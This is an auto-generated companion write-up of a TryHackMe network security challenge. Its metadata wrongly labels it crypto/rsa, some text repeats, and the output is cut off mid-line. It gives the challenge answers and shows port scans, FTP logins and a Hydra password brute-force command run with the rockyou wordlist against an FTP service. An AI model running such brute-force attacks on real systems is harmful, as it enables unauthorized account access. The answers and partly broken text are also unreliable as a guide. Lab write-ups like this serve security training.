# Net Sec Challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B6F985467B86E3D2`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Net Sec Challenge.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Net%20Sec%20Challenge.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Congratulations. In this module, we have learned about passive reconnaissance, active reconnaissance, Nmap, protocols and services, and attacking logins with Hydra. Time to continue your journey with a new module. *No answer needed* [[Protocols and Servers 2]]

## Concept

Congratulations. In this module, we have learned about passive reconnaissance, active reconnaissance, Nmap, protocols and services, and attacking logins with Hydra. Time to continue your journey with a new module. *No answer needed* [[Protocols and Servers 2]]

## Objective

Reproduce the documented solution for Net Sec Challenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge Questions

## Tools

nmap, strings, file, hydra

## Phases

### analysis: Challenge Questions

You can answer the following questions using Nmap, Telnet, and Hydra. What is the highest port number being open less than 10,000? 8080* There is an open port outside the common 1000 ports; it is above 10,000. What is it? 10021* How many TCP ports are open? 6* What is the flag hidden in the HTTP server header? <REDACTED_FLAG>* What is the flag hidden in the SSH server header? <REDACTED_FLAG>* We have an FTP server listening on a nonstandard port. What is the version of the FTP server? *v

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ ftp {target_ip} 10021
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
Name ({target_ip}:kali): eddie
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||30110|)
150 Here comes the directory listing.
226 Directory send OK.
ftp> quit
221 Goodbye.
                                                                          
┌──(kali㉿kali)-[~]
└─$ ftp {target_ip} 10021
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
Name ({target_ip}:kali): quinn
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||30835|)
150 Here comes the directory listing.
-rw-rw-r--    1 1002     1002           18 Sep 20  2021 ftp_flag.txt
226 Directory send OK.
ftp> get ftp_flag.txt
local: ftp_flag.txt remote: ftp_flag.txt
229 Entering Extend

**Expected:** ┌──(kali㉿kali)-[~]
└─$ rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A 
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5000.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:80
Open {target_ip}:139
Open {target_ip}:445
Open {target_ip}:8080
Open {target_ip}:10021
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

[~] Starting Nmap 7.
...
┌──(kali㉿kali)-[~]
└─$ hydra -t 16 -l quinn -P /usr/share/wordlists/rockyou.txt -vV ftp://{target_ip}:10021
Hydra v9.3 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Net Sec Challenge.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Net%20Sec%20Challenge.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
